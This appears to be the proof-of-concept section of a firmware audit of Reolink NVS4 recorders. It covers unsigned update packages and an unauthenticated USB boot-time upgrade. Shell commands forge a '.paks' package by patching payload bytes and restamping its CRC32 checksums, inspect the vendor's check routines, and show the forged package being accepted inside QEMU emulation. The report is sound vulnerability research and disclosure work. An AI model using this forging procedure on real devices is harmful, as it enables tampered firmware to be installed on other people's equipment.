# PoC — Reolink NVS4, unsigned `.paks` + unauthenticated USB boot-time upgrade (B08-13)

All paths are relative to the report directory. Scratch goes to a work directory `W`
(= `_work/`, delete it afterwards). Tools from the conda env:
`export PATH=$HOME/.conda/envs/iotverify/bin:$HOME/.local/go/bin:$PATH`.

## 1. Parse / forge the update container (Python standard library only)

```sh
mkdir -p W/zip W/extract W/poc && python3 -I -c "import zipfile,sys; zipfile.ZipFile(sys.argv[1]).extractall(sys.argv[2])" \
    ~/FirmwareUpdateAudit/downloads/batch_08/reolink/NVS4_v3.6.4.473_26021144.zip W/zip
python3 -I poc/paks_tool.py info W/zip/NVS4.473_26021144.paks        # 9 CRC32 values reproduce
python3 -I poc/paks_tool.py forge W/zip/NVS4.473_26021144.paks W/poc/forged.paks --patch logo=0x26:50574e44
python3 -I poc/paks_tool.py forge W/zip/NVS4.473_26021144.paks W/poc/tampered2.paks --patch logo=0x26:50574e44 --keep-img-crc
python3 -I poc/paks_tool.py extract W/zip/NVS4.473_26021144.paks W/extract
python3 -I poc/fdt_mtd_table.py W/extract/fdt.img            # NAND partition table from the device tree
```

`forge --patch <image>=<offset>:<hex>` rewrites payload bytes and restamps the image CRC32,
the board-header CRC32 and the container CRC32 (`bc_gen_crc`: CRC-32, init 0, no final XOR).
`--keep-img-crc` leaves the per-image value untouched (negative control).

## 2. Static evidence

```sh
PY=~/.conda/envs/iotverify/bin/python        # capstone + pyelftools
$PY -I poc/armx.py W/app/update range 0x17240 0x172c0     # container CRC32 check
$PY -I poc/armx.py W/app/update range 0x17418 0x174e4     # per-image CRC32 check
$PY -I poc/armx.py W/app/do_before_app range 0x11e60 0x11f64   # USB boot-time upgrade
$PY -I poc/armx.py W/app/upgrade range 0x313f0 0x314c0       # "cp -rf %s %s" -> pip_system
```

## 3. Level 2 (qemu-user), optional

```sh
# W/fs/341990191/rootfs = vendor rootfs (ubireader_extract_files W/extract/fs.img) with the
# SquashFS app partition (ubireader_extract_images + unsquashfs) at /mnt/app, exec bits restored
bash poc/emu/run_l2.sh "$PWD/W/fs/341990191/rootfs" "$PWD/W"
```
Runs the unmodified `update` under `qemu-arm -L <rootfs> -E PATH=/no-such-dir` on the original,
the forged and a tampered package. It stops at `flash init failed` (no `/dev/mtd` on the host)
and shows that the flasher ends with `system("reboot")` — hence the PATH override. The script
also creates `W/poc/tampered.paks` (payload patched, no CRC32 restamped), the second control.

## 4. Level 1 (full-system QEMU) — the PoC of the report

```sh
# a) kernel modules matching the lab kernel (nandsim, softdog, mtdblock, mtd_blkdevs)
mkdir -p W/kmod && cd W/kmod && curl -sS -L -o k.deb \
    http://deb.debian.org/debian/pool/main/l/linux/linux-image-6.1.0-50-armmp_6.1.176-1_armhf.deb
ar x k.deb data.tar.xz && tar -xJf data.tar.xz --wildcards \
    '*/kernel/drivers/mtd/nand/raw/nandsim.ko' '*/kernel/drivers/watchdog/softdog.ko' \
    '*/kernel/drivers/mtd/mtd_blkdevs.ko' '*/kernel/drivers/mtd/mtdblock.ko'; cd -
# b) initramfs: vendor rootfs (+ /mnt/app) + /lab overlay (modules, guest scripts, packages)
mkdir -p W/emu/lab/poc && cp W/poc/forged.paks W/poc/tampered2.paks W/emu/lab/poc/
bash poc/emu/build_boot.sh "$PWD/W/fs/341990191/rootfs" "$PWD/W" "$PWD/W/kmod" "$PWD/W/emu/lab"
# c) one VM at a time; the package on the "USB stick" is selected on the kernel command line
bash poc/emu/run_vm_poc.sh "$PWD/W" forged7 forged.paks        # accepted, images written, reboot
bash poc/emu/run_vm_poc.sh "$PWD/W" tampered2 tampered2.paks   # 'img:logo crc:0x... not match:0x...'
```
Output per run: `W/emu/run-<tag>/console.clean.log` (serial console), `key-lines.txt`,
`qemu-command.txt`. Copy them into `emulation_evidence/` before deleting `W/`.

What the lab adds to the guest (vendor binaries and init scripts stay untouched):
`nandsim` NAND with the device partition sizes, a bind-mounted `/proc/mtd` file with the device
partition names, `softdog` as `/dev/watchdog`, and the USB stick (directory `/lab/usb`,
bind-mounted by `poc/emu/usb_mount_shim.sh` installed as `/usr/local/bin/mount`;
`/dev/usb/usbhd1` → an `mkfs.vfat`-ed virtio disk so that vendor `blkid` reports `vfat`).
